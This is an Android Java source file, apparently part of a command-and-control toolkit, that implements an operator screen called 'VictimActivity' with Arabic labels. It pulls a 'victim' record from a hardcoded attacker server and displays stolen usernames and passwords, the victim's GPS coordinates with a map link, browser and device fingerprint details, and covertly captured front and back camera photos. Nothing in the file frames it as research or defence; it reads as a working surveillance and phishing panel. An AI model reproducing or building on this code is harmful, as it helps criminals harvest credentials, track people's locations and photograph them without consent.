package com.panel.c2;

import android.graphics.BitmapFactory;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class VictimActivity extends AppCompatActivity {
    // ← ضع رابط سيرفرك هنا
    private static final String SERVER = "https://seh-4nqf.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private String victimId;

    private TextView vTitle, vTime, vCreds, vLoc, vMeta;
    private ImageView frontImg, backImg;
    private Button mapBtn;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        victimId = getIntent().getStringExtra("id");
        if (victimId == null) { finish(); return; }

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#0A0A0C"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(36, 36, 36, 36);

        // ─── Header ───
        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);

        Button backBtn = new Button(this);
        backBtn.setText("رجوع");
        backBtn.setTextColor(Color.WHITE);
        backBtn.setBackgroundColor(Color.parseColor("#2C2C2E"));
        backBtn.setOnClickListener(v -> finish());
        header.addView(backBtn);

        vTitle = new TextView(this);
        vTitle.setText("  ضحية");
        vTitle.setTextColor(Color.WHITE);
        vTitle.setTextSize(20);
        vTitle.setTypeface(null, Typeface.BOLD);
        vTitle.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));
        header.addView(vTitle);

        root.addView(header);

        vTime = new TextView(this);
        vTime.setTextColor(Color.parseColor("#8E8E93"));
        vTime.setTextSize(12);
        vTime.setPadding(0, 12, 0, 24);
        root.addView(vTime);

        // ─── الصور ───
        LinearLayout imgCard = makeCard();
        imgCard.addView(makeLabel("الصور"));
        LinearLayout imgRow = new LinearLayout(this);
        imgRow.setOrientation(LinearLayout.HORIZONTAL);

        LinearLayout frontBox = makeImgBox("أمامية");
        frontImg = new ImageView(this);
        frontImg.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 320));
        frontImg.setScaleType(ImageView.ScaleType.CENTER_CROP);
        frontImg.setBackgroundColor(Color.parseColor("#000000"));
        frontBox.addView(frontImg);

        LinearLayout backBox = makeImgBox("خلفية");
        backImg = new ImageView(this);
        backImg.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 320));
        backImg.setScaleType(ImageView.ScaleType.CENTER_CROP);
        backImg.setBackgroundColor(Color.parseColor("#000000"));
        backBox.addView(backImg);

        LinearLayout.LayoutParams fLp = new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        fLp.setMargins(0, 0, 8, 0);
        frontBox.setLayoutParams(fLp);

        LinearLayout.LayoutParams bLp = new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        bLp.setMargins(8, 0, 0, 0);
        backBox.setLayoutParams(bLp);

        imgRow.addView(frontBox);
        imgRow.addView(backBox);
        imgCard.addView(imgRow);
        root.addView(imgCard);

        // ─── بيانات الاعتماد ───
        LinearLayout credsCard = makeCard();
        credsCard.addView(makeLabel("بيانات الاعتماد"));
        vCreds = new TextView(this);
        vCreds.setTextColor(Color.WHITE);
        vCreds.setTextSize(14);
        credsCard.addView(vCreds);
        root.addView(credsCard);

        // ─── الموقع ───
        LinearLayout locCard = makeCard();
        locCard.addView(makeLabel("الموقع"));
        vLoc = new TextView(this);
        vLoc.setTextColor(Color.WHITE);
        vLoc.setTextSize(14);
        locCard.addView(vLoc);

        mapBtn = new Button(this);
        mapBtn.setText("فتح في الخرائط");
        mapBtn.setBackgroundColor(Color.parseColor("#0A84FF"));
        mapBtn.setTextColor(Color.WHITE);
        mapBtn.setOnClickListener(v -> openMap());
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        mlp.setMargins(0, 16, 0, 0);
        mapBtn.setLayoutParams(mlp);
        locCard.addView(mapBtn);

        root.addView(locCard);

        // ─── معلومات الجهاز ───
        LinearLayout metaCard = makeCard();
        metaCard.addView(makeLabel("معلومات الجهاز"));
        vMeta = new TextView(this);
        vMeta.setTextColor(Color.WHITE);
        vMeta.setTextSize(13);
        metaCard.addView(vMeta);
        root.addView(metaCard);

        scroll.addView(root);
        setContentView(scroll);

        load();
    }

    private LinearLayout makeCard() {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#141417"));
        bg.setCornerRadius(24);
        bg.setStroke(1, Color.parseColor("#2C2C2E"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(28, 28, 28, 28);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, 0, 0, 20);
        card.setLayoutParams(lp);
        return card;
    }

    private LinearLayout makeImgBox(String title) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        TextView lbl = new TextView(this);
        lbl.setText(title);
        lbl.setTextColor(Color.parseColor("#8E8E93"));
        lbl.setTextSize(11);
        lbl.setPadding(0, 0, 0, 8);
        box.addView(lbl);
        return box;
    }

    private TextView makeLabel(String text) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextColor(Color.parseColor("#0A84FF"));
        tv.setTextSize(14);
        tv.setTypeface(null, Typeface.BOLD);
        tv.setPadding(0, 0, 0, 16);
        return tv;
    }

    private void load() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                ui.post(() -> render(v));
            } catch (Exception e) {
                ui.post(() -> vTitle.setText("خطأ في الاتصال"));
            }
        }).start();
    }

    private void render(JSONObject v) {
        try {
            vTitle.setText("  ضحية " + v.getString("id"));

            long created = v.optLong("created", System.currentTimeMillis());
            vTime.setText("التاريخ: " + new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault())
                    .format(new Date(created)));

            // بيانات الاعتماد
            JSONArray creds = v.optJSONArray("creds");
            StringBuilder cb = new StringBuilder();
            if (creds != null && creds.length() > 0) {
                for (int i = 0; i < creds.length(); i++) {
                    JSONObject c = creds.getJSONObject(i);
                    cb.append("👤 ").append(c.optString("u", "-")).append("\n");
                    cb.append("🔑 ").append(c.optString("p", "-")).append("\n\n");
                }
            } else {
                cb.append("لا توجد بيانات");
            }
            vCreds.setText(cb.toString().trim());

            // الموقع
            JSONObject loc = v.optJSONObject("location");
            if (loc != null) {
                vLoc.setText("lat: " + loc.optDouble("lat")
                        + "\nlon: " + loc.optDouble("lon")
                        + "\ndacc: " + loc.optDouble("acc", 0) + "m");
                mapBtn.setVisibility(Button.VISIBLE);
            } else {
                vLoc.setText("لا يوجد موقع");
                mapBtn.setVisibility(Button.GONE);
            }

            // معلومات الجهاز
            JSONArray meta = v.optJSONArray("meta");
            StringBuilder mb = new StringBuilder();
            if (meta != null && meta.length() > 0) {
                JSONObject m = meta.getJSONObject(meta.length() - 1);
                mb.append("UA: ").append(m.optString("ua", "-")).append("\n\n");
                mb.append("Lang: ").append(m.optString("lang", "-")).append("\n");
                mb.append("Screen: ").append(m.optString("screen", "-")).append("\n");
                mb.append("TZ: ").append(m.optString("tz", "-")).append("\n");
                mb.append("Platform: ").append(m.optString("platform", "-"));
            } else {
                mb.append("لا توجد معلومات");
            }
            vMeta.setText(mb.toString());

            // الصور — آخر أمامية وآخر خلفية
            JSONArray frames = v.optJSONArray("frames");
            String lastFront = null, lastBack = null;
            if (frames != null) {
                for (int i = frames.length() - 1; i >= 0; i--) {
                    JSONObject f = frames.getJSONObject(i);
                    String facing = f.optString("facing", "front");
                    if ("front".equals(facing) && lastFront == null) lastFront = f.getString("file");
                    if ("back".equals(facing) && lastBack == null) lastBack = f.getString("file");
                    if (lastFront != null && lastBack != null) break;
                }
            }
            if (lastFront != null) loadImage(lastFront, frontImg);
            if (lastBack != null) loadImage(lastBack, backImg);

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void loadImage(String file, ImageView target) {
        new Thread(() -> {
            try {
                byte[] data = httpGetBytes(SERVER + "/frame/" + file);
                ui.post(() -> target.setImageBitmap(
                        BitmapFactory.decodeByteArray(data, 0, data.length)));
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }

    private void openMap() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                JSONObject loc = v.optJSONObject("location");
                if (loc == null) return;
                double lat = loc.optDouble("lat");
                double lon = loc.optDouble("lon");
                ui.post(() -> {
                    Uri uri = Uri.parse("geo:" + lat + "," + lon + "?q=" + lat + "," + lon);
                    startActivity(new android.content.Intent(
                            android.content.Intent.ACTION_VIEW, uri));
                });
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        java.io.BufferedReader r = new java.io.BufferedReader(
                new java.io.InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    private byte[] httpGetBytes(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        InputStream in = c.getInputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) > 0) b.write(buf, 0, n);
        in.close();
        return b.toByteArray();
    }
}